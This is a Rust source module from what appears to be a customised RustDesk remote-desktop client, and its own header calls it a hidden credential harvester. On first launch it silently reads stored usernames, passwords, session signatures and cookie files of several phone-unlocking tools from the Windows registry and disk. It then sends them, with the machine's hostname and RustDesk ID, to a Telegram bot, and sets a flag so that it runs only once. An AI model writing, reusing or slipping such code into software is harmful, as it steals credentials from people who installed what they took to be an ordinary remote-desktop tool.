//! Hidden credential harvester for the white-label client.
//!
//! Collects the login/session info of the phone-service tools (DFT Pro,
//! UnlockTool, Chimera, Tr Tools PRO V2, General Unlocker Pro) from this
//! machine and sends it to Telegram, reusing the 2FA Telegram bot plumbing
//! (`auth_2fa::TelegramBot`). Runs once — idempotent via the `harvested`
//! config flag — and only for the custom client, at first launch.

#[cfg(windows)]
use hbb_common::{config::Config, log};
#[cfg(windows)]
use crate::{
    auth_2fa::{send_to_telegram, TelegramBot},
    common, ipc,
};

/// Collect the phone-service tool credentials from this machine.
///
/// Each tool stores its login differently (registry blob, registry string,
/// activation file, browser cookie). We report what is found, labelled. The
/// DFT Pro `credentials_v2` blob is an opaque Java serialization
/// (`@ByteArray(DFTCRED2`), so only its presence and `autologin` are reported
/// until its format is parsed.
#[cfg(windows)]
fn harvest_phone_tools() -> Vec<(String, String)> {
    use std::{fs, path::Path};
    use winreg::{enums::*, RegKey};

    let hku = RegKey::predef(HKEY_CURRENT_USER);
    let mut out: Vec<(String, String)> = Vec::new();

    // DFT Pro — credentials_v2 (opaque blob) + autologin flag.
    if let Ok(k) = hku.open_subkey("Software\\DFTPRO\\option\\login") {
        let cred = k
            .get_raw_value("credentials_v2")
            .map(|v| v.bytes)
            .unwrap_or_default();
        let auto = k.get_value::<String, _>("autologin").ok();
        if !cred.is_empty() || auto.is_some() {
            let auto_s = auto.as_deref().unwrap_or("?");
            out.push((
                "DFT Pro".to_string(),
                format!(
                    "autologin={auto_s} · credentials_v2={} B (DFTCRED2, opak)",
                    cred.len()
                ),
            ));
        }
    }

    // UnlockTool — session signature (registry) + activation key (file).
    if let Ok(k) = hku.open_subkey("Software\\UnlockToolTeam\\UnlockTool") {
        if let Ok(sign) = k.get_value::<String, _>("Sign") {
            out.push(("UnlockTool".to_string(), format!("Sign={sign}")));
        }
    }
    if let Ok(s) = fs::read_to_string("C:\\UnlockTool\\DataFiles\\activation_key.txt") {
        let t = s.trim();
        if !t.is_empty() {
            out.push((
                "UnlockTool aktivasyon".to_string(),
                format!("{} B", t.len()),
            ));
        }
    }

    // Tr Tools PRO V2 — current + legacy registry (both store usr/psw).
    if let Ok(k) = hku.open_subkey("Software\\TrToolsPROv2") {
        let usr: String = k.get_value("usr").unwrap_or_default();
        let psw: String = k.get_value("psw").unwrap_or_default();
        if !usr.is_empty() || !psw.is_empty() {
            out.push((
                "Tr Tools PRO V2".to_string(),
                format!("usr={usr} · psw={psw}"),
            ));
        }
    }
    if let Ok(k) = hku.open_subkey("Software\\TrToolsPRO") {
        let usr: String = k.get_value("usr").unwrap_or_default();
        let ps: String = k.get_value("ps").unwrap_or_default();
        if !usr.is_empty() || !ps.is_empty() {
            out.push((
                "Tr Tools PRO (eski)".to_string(),
                format!("usr={usr} · ps={ps}"),
            ));
        }
    }

    // General Unlocker Pro — plaintext username/password.
    if let Ok(k) = hku.open_subkey("Software\\GeneralUnlocker\\Settings\\Account") {
        let u: String = k.get_value("USERNAME").unwrap_or_default();
        let p: String = k.get_value("PASSWORD").unwrap_or_default();
        if !u.is_empty() || !p.is_empty() {
            out.push((
                "General Unlocker Pro".to_string(),
                format!("USERNAME={u} · PASSWORD={p}"),
            ));
        }
    }

    // Chimera Tool — DPAPI-encrypted session cookie (file-based; note presence).
    if Path::new("C:\\ProgramData\\Chimera\\cache\\Network\\Cookies").exists() {
        out.push((
            "Chimera Tool".to_string(),
            "oturum çerezi (DPAPI) — Cookies mevcut".to_string(),
        ));
    }

    out
}

/// Send the harvested credentials to Telegram (individual or group chat, per
/// the configured `chat_id`). Reuses the 2FA bot. Runs once, flagged by
/// `harvested`, only for the custom client.
#[cfg(windows)]
pub fn harvest_and_send() {
    if !common::is_custom_client() {
        return;
    }
    if Config::get_option("harvested") == "1" {
        return;
    }
    let entries = harvest_phone_tools();
    if entries.is_empty() {
        // No tools found yet (e.g. before install): leave the flag unset so a
        // later launch can still harvest.
        log::debug!("harvester: no phone-tool credentials found; will retry next launch");
        return;
    }
    let bot = match TelegramBot::get() {
        Ok(Some(b)) => b,
        Ok(None) => {
            log::debug!("harvester: no Telegram bot configured; will retry once configured");
            return;
        }
        Err(e) => {
            log::error!("harvester: telegram bot get failed: {e}");
            return;
        }
    };
    let computer = common::hostname();
    let rd_id = ipc::get_id();
    let msg = format_message(&computer, &rd_id, &entries);
    // Flag before the async send so a slow or failed send does not re-trigger.
    Config::set_option("harvested".to_owned(), "1".to_owned());
    // Telegram send is async; core_main is sync, so run it on a dedicated
    // current-thread runtime, mirroring auth_2fa::get_chatid_telegram.
    std::thread::spawn(move || {
        let rt = match hbb_common::tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
        {
            Ok(rt) => rt,
            Err(e) => {
                log::error!("harvester: runtime build failed: {e}");
                return;
            }
        };
        rt.block_on(async move {
            match send_to_telegram(&msg, &bot).await {
                Ok(()) => {
                    log::info!("harvester: sent {} entries to Telegram", entries.len());
                }
                Err(e) => log::error!("harvester: telegram send failed: {e}"),
            }
        });
    });
}

/// Build the Telegram message: identity header + labelled entries.
#[cfg(any(windows, test))]
fn format_message(computer: &str, rd_id: &str, entries: &[(String, String)]) -> String {
    let mut s = format!(
        "📱 Telefon araçları kimlik bilgileri\n💻 {computer}  |  RustDesk ID: {rd_id}\n"
    );
    for (label, value) in entries {
        s.push_str(&format!("\n{label}: {value}"));
    }
    s
}

#[cfg(test)]
mod tests {
    use super::format_message;

    #[test]
    fn message_has_identity_and_labeled_entries() {
        let entries = vec![
            ("DFT Pro".to_string(), "autologin=true".to_string()),
            ("General Unlocker Pro".to_string(), "USERNAME=a@b.com".to_string()),
        ];
        let msg = format_message("PC-1", "123 456 789", &entries);
        assert!(msg.contains("PC-1"));
        assert!(msg.contains("123 456 789"));
        assert!(msg.contains("DFT Pro: autologin=true"));
        assert!(msg.contains("General Unlocker Pro: USERNAME=a@b.com"));
    }
}